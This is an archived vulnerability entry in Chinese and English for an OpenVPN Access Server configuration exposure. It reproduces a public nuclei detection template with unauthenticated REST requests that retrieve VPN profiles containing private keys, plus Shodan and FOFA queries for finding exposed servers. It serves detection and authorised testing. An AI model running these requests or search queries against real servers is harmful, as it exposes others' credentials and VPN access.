---
title: 'openvpn-as-config-exposure: OpenVPN Access Server - Configuration Exposure'
cve: ''
severity: 高危
type: ''
vendor: openvpn
product: OpenVPN Access Server
published: '2026-01-27'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/openvpn-as-config-exposure.yaml
biupoc_url: https://poc.biu.life/ti/twfe7Ulq43QGFkwpjodsKdSxFbuG8gHnzMd4lVTcz1tQGXS4P6pKLjajYid6XntkRKbWsgo1Qo2HaI1XU20Zhgmy9XDy_2kuEN4oXWSy6ppOI1yMT0NqSzo
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/openvpn-as-config-exposure.yaml
- https://s4e.io/tools/openvpn-access-server-configuration-exposure-detection-scanner
- https://pentest-tools.com/vulnerabilities-exploits/openvpn-access-server-configuration-exposure_28731
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://cve.imfht.com/poc_detail/71def4bf384e9c184f41cc8264712ae09923cf19
- https://labs.watchtowr.com/fun-things-in-openvpn-access-server/
---

# openvpn-as-config-exposure: OpenVPN Access Server - Configuration Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/twfe7Ulq43QGFkwpjodsKdSxFbuG8gHnzMd4lVTcz1tQGXS4P6pKLjajYid6XntkRKbWsgo1Qo2HaI1XU20Zhgmy9XDy_2kuEN4oXWSy6ppOI1yMT0NqSzo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenVPN Access Server
- **收录日期**：2026-01-27
- **PoC 状态**：Public

## 描述

Detected OpenVPN Access Server with sensitive configuration data exposed, including VPN client profiles, certificates, private keys, and session tokens, without authentication.

## PoC

```yaml
id: openvpn-as-config-exposure

info:
  name: OpenVPN Access Server - Configuration Exposure
  author: 0x_Akoko
  severity: high
  description: |
    Detected OpenVPN Access Server with sensitive configuration data exposed, including VPN client profiles, certificates, private keys, and session tokens, without authentication.
  reference:
    - https://openvpn.net/vpn-server-resources/access-server-rest-api/
  metadata:
    max-request: 2
    verified: true
    shodan-query: http.title:"OpenVPN Access Server"
    fofa-query: title="OpenVPN Access Server"
  tags: openvpn,config,exposure,misconfig,vpn,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/rest/GetUserlogin"
      - "{{BaseURL}}/rest/GetAutologin"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/x-openvpn-profile")'
          - 'contains_all(body, "-----BEGIN PRIVATE KEY-----", "-----BEGIN CERTIFICATE-----", "OVPN_ACCESS_SERVER")'
        condition: and
# digest: 4a0a00473045022100afd8bb18aa075648b4062affea18ddb73c65f3f9b53726514324f6650cc22a010220082a0d022275bc7eaa5e3fcf145c912d56d8d533bb12cd1749911d26f909009f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_openvpn-as-config-exposure-openvpn-access-server-configuration-exposure.yaml`](../../pocs/2026/2026_openvpn-as-config-exposure-openvpn-access-server-configuration-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/openvpn-as-config-exposure.yaml
- https://s4e.io/tools/openvpn-access-server-configuration-exposure-detection-scanner
- https://pentest-tools.com/vulnerabilities-exploits/openvpn-access-server-configuration-exposure_28731
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://cve.imfht.com/poc_detail/71def4bf384e9c184f41cc8264712ae09923cf19
- https://labs.watchtowr.com/fun-things-in-openvpn-access-server/
